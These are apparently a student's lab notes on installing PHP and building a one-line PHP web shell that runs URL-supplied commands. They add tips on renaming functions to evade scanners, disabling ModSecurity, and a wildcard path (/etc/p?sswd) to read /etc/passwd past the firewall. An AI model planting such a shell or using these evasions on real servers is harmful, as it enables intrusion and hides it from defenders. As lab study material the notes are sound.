## Installing PHP:
- **dnf module list php** -> displays a list of available php versions<br>
- **dnf module enable php:8.2** -> enable a version<br>
- **dnf install php php-cli php-gd php-curl php-zip php-mbstring** -> installs typical php modules
***
## Building a PHP Shell:
_<_?php and ?_>_ are the opening/closing tags<br> 
<**pre**> tags allow the text to be more readable<br>
Using the system() function and $_GET[] we can build a php file that executes anything that is passed to GET from the URL.<br><br>
_For example..._<br>
If we write _<_?php system($_GET['cmd'])?> and we type http://10.0.17.105/php.info?cmd=whoami in a browser(10.0.17.105 being the address of the computer that has the php file on it):<br>
The browser will write "apache":<br>
<img width="550" height="107" alt="{E12C3EF6-D4D3-4125-8392-3418F1305ED3}" src="https://github.com/user-attachments/assets/0739f81d-da9d-43c5-a7b2-b3d926ffd099" /><br>
Another command as an example:<br>
<img width="501" height="97" alt="{80DE7D07-969D-4F87-886C-9FC28A27DD1B}" src="https://github.com/user-attachments/assets/1120a703-cffa-490b-b277-22ea51884c00" /><br>
If you wanted to use a command with a space in it, such as cat, you would need to type is as cat%20FILE-PATH:
<img width="585" height="427" alt="{2831B09C-CC0C-4D04-BB3A-1D0652E7C92E}" src="https://github.com/user-attachments/assets/6502df83-be1e-4ea0-be29-9b3d1c9fd905" /><br>
***
## Securing a PHP Shell:
Replace common words like system and exec with variables such as _, __, or ___, and so on. This makes it much harder for scanners to find vulnerabilities.<br>
Writing code that only uses the GET method to execute a command will look something like:<br>
<img width="294" height="18" alt="{E907EDE8-DC17-4125-8A6E-16C088178174}" src="https://github.com/user-attachments/assets/66997d5a-4b33-487e-b726-76e63a130797" /><br>
To use this format, this is what the execution would look like:
<img width="559" height="94" alt="{D5F477A4-008E-4821-B60F-C3CEAEB857CE}" src="https://github.com/user-attachments/assets/86c2cefe-f335-4345-95b7-1dddf380e50f" /><br>
***
## TROUBLESHOOTING:
1. I could not access /etc/passwd because Mod_Security would block it. I disabled Mod_Security by editting /etc/httpd/conf.d/mod_security.conf and changing SecRuleEngine **On** to SecRuleEngine **Off**.<br>
2. I also learned that SecRuleEngine does not block the ? wildcard so /etc/p?sswd did work!

